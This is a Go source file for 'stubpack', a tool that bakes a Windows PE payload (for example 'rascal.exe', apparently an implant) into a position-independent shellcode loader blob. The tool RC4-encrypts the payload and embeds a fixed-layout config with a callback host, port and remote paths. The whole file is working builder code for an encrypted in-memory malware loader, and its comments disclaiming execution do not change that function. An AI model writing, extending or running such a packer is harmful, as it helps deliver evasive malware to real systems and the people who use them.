// Command stubpack bakes a PE payload into a Mode-3 PIC loader blob.
//
// It is the ACQUISITION half of the Mode-3 loader in stub-src/shellcode/: the C
// stub (stub.c) decodes and maps a payload, and this tool puts that payload where
// the stub's find_config() will find it. The two agree on exactly two things, so
// both are pinned rather than assumed:
//
//	layout   [ .text (flat) ][ stub_config_t (608 B) ][ u32be(len) || rc4(key, PE) ]
//	crypto   the loaderpack wire format (pkg/loaderpack); RC4 = standard KSA+PRGA
//
// The 608-byte struct is written here as raw little-endian bytes at FIXED offsets
// and read back by C at the same offsets. Those offsets are pinned by
// _Static_assert on the C side (stub.h) and by unsafe.Offsetof + a byte-layout
// test on this side, so they can only drift together into something that will not
// build. That is CLAUDE.md pitfall 88 made a rule: a struct whose SIZE is right and
// whose OFFSETS are wrong is invisible to every compiler and fails only at load.
//
// ACQUISITION ONLY. This does not build the stub (stub-src/shellcode/build.sh
// does) and it does not run anything. The acquire->decode->exec chain has never
// been run on Windows; see stub-src/shellcode/README.md for the standing rest-gaps.
package main

import (
	"bytes"
	"crypto/rand"
	"crypto/sha256"
	"debug/pe"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"strings"

	"internal/sync-mesh/pkg/loaderpack"
)

// Fixed layout constants. These mirror stub.h; a change to one without the other
// is caught by the C _Static_assert and by cmd/stubpack's layout test.
const (
	cfgSize      = 608 // sizeof(stub_config_t)
	hostMax      = 128 // RD_CFG_HOST_MAX
	pathMax      = 192 // RD_CFG_PATH_MAX
	keyMax       = 64  // RD_CFG_KEY_MAX
	marker       = uint64(0x524443474653)
	machineAMD64 = 0x8664
)

// Config mirrors stub_config_t field-for-field and in order. Its Go offsets are
// asserted against stub.h's offsets in the test, so a field cannot be added here
// without the C side being updated to match.
type Config struct {
	Marker      uint64
	MarkerXOR   uint64
	Port        uint16
	Host        [hostMax]byte
	PayloadPath [pathMax]byte
	KeyPath     [pathMax]byte
	RC4Key      [keyMax]byte
	RC4KeyLen   uint8
	_pad        [5]byte // explicit; keeps PayloadLen at offset 600 (8-byte aligned)
	PayloadLen  uint64
}

// configFieldOffsets is the layout contract as data, so the test asserts the same
// numbers stub.h pins with _Static_assert instead of duplicating them by hand.
var configFieldOffsets = []struct {
	name string
	off  uintptr
}{
	{"marker", 0},
	{"marker_xor", 8},
	{"port", 16},
	{"host", 18},
	{"payload_path", 146},
	{"key_path", 338},
	{"rc4_key", 530},
	{"rc4_key_len", 594},
	{"payload_len", 600},
}

// encodeConfig renders the struct as its 608 on-wire bytes. It writes by explicit
// offset rather than via binary.Write: the offsets here ARE the contract, and an
// explicit put makes a future field reorder a visible diff rather than a silent
// shift of everything after it.
func encodeConfig(c Config) []byte {
	b := make([]byte, cfgSize)
	le := binary.LittleEndian
	le.PutUint64(b[0:], c.Marker)
	le.PutUint64(b[8:], c.MarkerXOR)
	le.PutUint16(b[16:], c.Port)
	copy(b[18:], c.Host[:])
	copy(b[146:], c.PayloadPath[:])
	copy(b[338:], c.KeyPath[:])
	copy(b[530:], c.RC4Key[:])
	b[594] = c.RC4KeyLen
	// b[595:600] is padding; left zero.
	le.PutUint64(b[600:], c.PayloadLen)
	return b
}

// packParams is the operator's request, already read from disk.
type packParams struct {
	stub        []byte
	payload     []byte
	key         []byte
	host        string
	port        uint16
	payloadPath string
	keyPath     string
}

// pack builds the blob: stub bytes, the config, then the framed payload. The frame
// is loaderpack's raw disguise, which is exactly u32be(len) || rc4(key, payload) —
// byte-for-byte what the C payload_decode() reads.
func pack(p packParams) ([]byte, Config, error) {
	if len(p.stub) == 0 {
		return nil, Config{}, errors.New("stub is empty")
	}
	if len(p.payload) == 0 {
		return nil, Config{}, errors.New("payload is empty")
	}
	if len(p.key) == 0 || len(p.key) > keyMax {
		return nil, Config{}, fmt.Errorf("key must be 1..%d bytes, got %d", keyMax, len(p.key))
	}
	if len(p.host) >= hostMax {
		return nil, Config{}, fmt.Errorf("host must be < %d bytes, got %d", hostMax, len(p.host))
	}
	if len(p.payloadPath) >= pathMax {
		return nil, Config{}, fmt.Errorf("payload path must be < %d bytes, got %d", pathMax, len(p.payloadPath))
	}
	if len(p.keyPath) >= pathMax {
		return nil, Config{}, fmt.Errorf("key path must be < %d bytes, got %d", pathMax, len(p.keyPath))
	}

	frame, err := loaderpack.Encode(p.payload, p.key, loaderpack.DisguiseRaw)
	if err != nil {
		return nil, Config{}, fmt.Errorf("frame payload: %w", err)
	}

	var c Config
	c.Marker = marker
	c.MarkerXOR = ^marker
	c.Port = p.port
	copy(c.Host[:], p.host)
	copy(c.PayloadPath[:], p.payloadPath)
	copy(c.KeyPath[:], p.keyPath)
	copy(c.RC4Key[:], p.key)
	c.RC4KeyLen = uint8(len(p.key))
	c.PayloadLen = uint64(len(frame)) // FRAME length: the 4-byte header IS included

	blob := make([]byte, 0, len(p.stub)+cfgSize+len(frame))
	blob = append(blob, p.stub...)
	blob = append(blob, encodeConfig(c)...)
	blob = append(blob, frame...)
	return blob, c, nil
}

// manifest is written next to the artifact so an operator (or detection content)
// knows where the config and payload sit without re-deriving it by scanning.
type manifest struct {
	Stub          string `json:"stub"`
	StubSHA256    string `json:"stub_sha256"`
	Blob          string `json:"blob"`
	BlobSHA256    string `json:"blob_sha256"`
	Size          int    `json:"size"`
	CfgOffset     int    `json:"cfg_offset"`
	CfgSize       int    `json:"cfg_size"`
	FrameOffset   int    `json:"frame_offset"`
	FrameSize     int    `json:"frame_size"`
	PayloadSize   int    `json:"payload_size"`
	PayloadSHA256 string `json:"payload_sha256"`
	RC4KeyHex     string `json:"rc4_key_hex"`
	Disguise      string `json:"disguise"`
	Machine       string `json:"machine"`
	Note          string `json:"note"`
}

func sha256Hex(b []byte) string {
	s := sha256.Sum256(b)
	return hex.EncodeToString(s[:])
}

func usage() {
	fmt.Fprint(os.Stderr, `stubpack — bake a PE payload into a Mode-3 PIC loader blob.

usage: stubpack -stub <stub.bin> -payload <rascal.exe> [options]

  -stub <path>         flat stub .bin from stub-src/shellcode/build.sh  (required)
  -payload <path>      PE32+ image to bake (e.g. rascal.exe)            (required)
  -out <path>          output blob (default: <payload>.mode3.bin)
  -key <text>          RC4 key as text
  -key-hex <hex>       RC4 key as hex
  -key-file <path>     RC4 key as raw bytes from a file
                       (none of the three: a random 32-byte key is generated and
                        printed — the key lives in the artifact either way)
  -host <name>         host baked into the config (for the fetch_https record)
  -port <n>            port baked into the config (default 0)
  -payload-path <p>    remote payload path recorded in the config
  -key-path <p>        remote key path recorded in the config
  -manifest <path>     JSON manifest path (default: <out>.manifest.json)
  -force               accept a payload that is not amd64 PE32+
  -quiet               do not print the manifest

Output: [ stub.bin ][ config (608 B) ][ u32be(len) || rc4(key, payload) ].
This is an ARTIFACT: nothing here runs the loader.
`)
}

func main() {
	fs := flag.NewFlagSet("stubpack", flag.ContinueOnError)
	fs.SetOutput(os.Stderr)
	fs.Usage = usage

	stubPath := fs.String("stub", "", "flat stub .bin (required)")
	payloadPath := fs.String("payload", "", "PE32+ payload to bake (required)")
	outPath := fs.String("out", "", "output blob (default <payload>.mode3.bin)")
	keyText := fs.String("key", "", "RC4 key as text")
	keyHex := fs.String("key-hex", "", "RC4 key as hex")
	keyFile := fs.String("key-file", "", "RC4 key as raw bytes from a file")
	host := fs.String("host", "", "host baked into the config")
	port := fs.Uint("port", 0, "port baked into the config")
	plPath := fs.String("payload-path", "", "remote payload path recorded in the config")
	keyPath := fs.String("key-path", "", "remote key path recorded in the config")
	mfPath := fs.String("manifest", "", "JSON manifest path (default <out>.manifest.json)")
	force := fs.Bool("force", false, "accept a payload that is not amd64 PE32+")
	quiet := fs.Bool("quiet", false, "do not print the manifest")

	if err := fs.Parse(os.Args[1:]); err != nil {
		os.Exit(2)
	}
	if *stubPath == "" || *payloadPath == "" {
		usage()
		os.Exit(2)
	}

	stub, err := os.ReadFile(*stubPath)
	if err != nil {
		fatal("read stub: %v", err)
	}
	payload, err := os.ReadFile(*payloadPath)
	if err != nil {
		fatal("read payload: %v", err)
	}
	machine, err := validatePayload(payload, *force)
	if err != nil {
		fatal("%v", err)
	}

	key, generated, err := resolveKey(*keyText, *keyHex, *keyFile)
	if err != nil {
		fatal("%v", err)
	}

	blob, cfg, err := pack(packParams{
		stub:        stub,
		payload:     payload,
		key:         key,
		host:        *host,
		port:        uint16(*port),
		payloadPath: *plPath,
		keyPath:     *keyPath,
	})
	if err != nil {
		fatal("pack: %v", err)
	}

	if *outPath == "" {
		base := strings.TrimSuffix(filepath.Base(*payloadPath), filepath.Ext(*payloadPath))
		*outPath = base + ".mode3.bin"
	}
	if err := os.WriteFile(*outPath, blob, 0o644); err != nil {
		fatal("write %s: %v", *outPath, err)
	}

	mf := manifest{
		Stub:          filepath.Base(*stubPath),
		StubSHA256:    sha256Hex(stub),
		Blob:          filepath.Base(*outPath),
		BlobSHA256:    sha256Hex(blob),
		Size:          len(blob),
		CfgOffset:     len(stub),
		CfgSize:       cfgSize,
		FrameOffset:   len(stub) + cfgSize,
		FrameSize:     len(blob) - len(stub) - cfgSize,
		PayloadSize:   len(payload),
		PayloadSHA256: sha256Hex(payload),
		RC4KeyHex:     hex.EncodeToString(cfg.RC4Key[:cfg.RC4KeyLen]),
		Disguise:      string(loaderpack.DisguiseRaw),
		Machine:       machine,
		Note: "acquisition only; the acquire->decode->exec chain is unverified on " +
			"Windows. The key is baked into the artifact on purpose: the artifact is the secret.",
	}
	if *mfPath == "" {
		*mfPath = *outPath + ".manifest.json"
	}
	mfBytes, err := json.MarshalIndent(mf, "", "  ")
	if err != nil {
		fatal("manifest: %v", err)
	}
	mfBytes = append(mfBytes, '\n')
	if err := os.WriteFile(*mfPath, mfBytes, 0o644); err != nil {
		fatal("write manifest: %v", err)
	}

	fmt.Fprintf(os.Stderr, "stubpack: wrote %s (%d bytes; stub %d + config %d + frame %d)\n",
		*outPath, len(blob), len(stub), cfgSize, mf.FrameSize)
	if generated {
		fmt.Fprintf(os.Stderr, "stubpack: generated RC4 key (hex): %s\n", mf.RC4KeyHex)
	}
	if !*quiet {
		fmt.Fprintf(os.Stderr, "stubpack: manifest %s\n%s", *mfPath, mfBytes)
	}
}

// validatePayload refuses anything exec_payload_impl would refuse, at build time
// instead of at load time. With -force it reports the machine it saw (or
// "unknown") and bakes anyway.
func validatePayload(payload []byte, force bool) (string, error) {
	f, err := pe.NewFile(bytes.NewReader(payload))
	if err != nil {
		if force {
			return "unknown", nil
		}
		return "", fmt.Errorf("payload is not a PE (%v); build the rascal for windows/amd64, or pass -force", err)
	}
	defer f.Close()

	name := machineName(f.Machine)
	if force {
		return name, nil
	}
	if _, ok := f.OptionalHeader.(*pe.OptionalHeader64); !ok {
		return "", fmt.Errorf("payload is not PE32+ (optional header is not 64-bit); exec_payload_impl maps PE32+ only — pass -force to override")
	}
	if f.Machine != machineAMD64 {
		return "", fmt.Errorf("payload machine is %#x (%s), not amd64 (0x%x); the loader targets x86-64 — pass -force to override",
			f.Machine, name, machineAMD64)
	}
	return name, nil
}

func machineName(m uint16) string {
	switch m {
	case 0x8664:
		return "amd64"
	case 0x014c:
		return "i386"
	case 0xaa64:
		return "arm64"
	default:
		return fmt.Sprintf("machine-%#x", m)
	}
}

// resolveKey picks the RC4 key from the flags. With none set it generates a random
// 32-byte key: the key is baked into the artifact either way, so there is nothing
// to keep out of the file, and a random default beats a shared literal.
func resolveKey(text, hexStr, file string) (key []byte, generated bool, err error) {
	set := 0
	for _, s := range []string{text, hexStr, file} {
		if s != "" {
			set++
		}
	}
	if set > 1 {
		return nil, false, errors.New("give at most one of -key, -key-hex, -key-file")
	}
	switch {
	case text != "":
		return []byte(text), false, nil
	case hexStr != "":
		b, err := hex.DecodeString(hexStr)
		if err != nil {
			return nil, false, fmt.Errorf("key-hex: %w", err)
		}
		return b, false, nil
	case file != "":
		b, err := os.ReadFile(file)
		if err != nil {
			return nil, false, fmt.Errorf("key-file: %w", err)
		}
		return b, false, nil
	}
	b := make([]byte, 32)
	if _, err := rand.Read(b); err != nil {
		return nil, false, fmt.Errorf("random key: %w", err)
	}
	return b, true, nil
}

func fatal(format string, a ...any) {
	fmt.Fprintf(os.Stderr, "stubpack: "+format+"\n", a...)
	os.Exit(1)
}
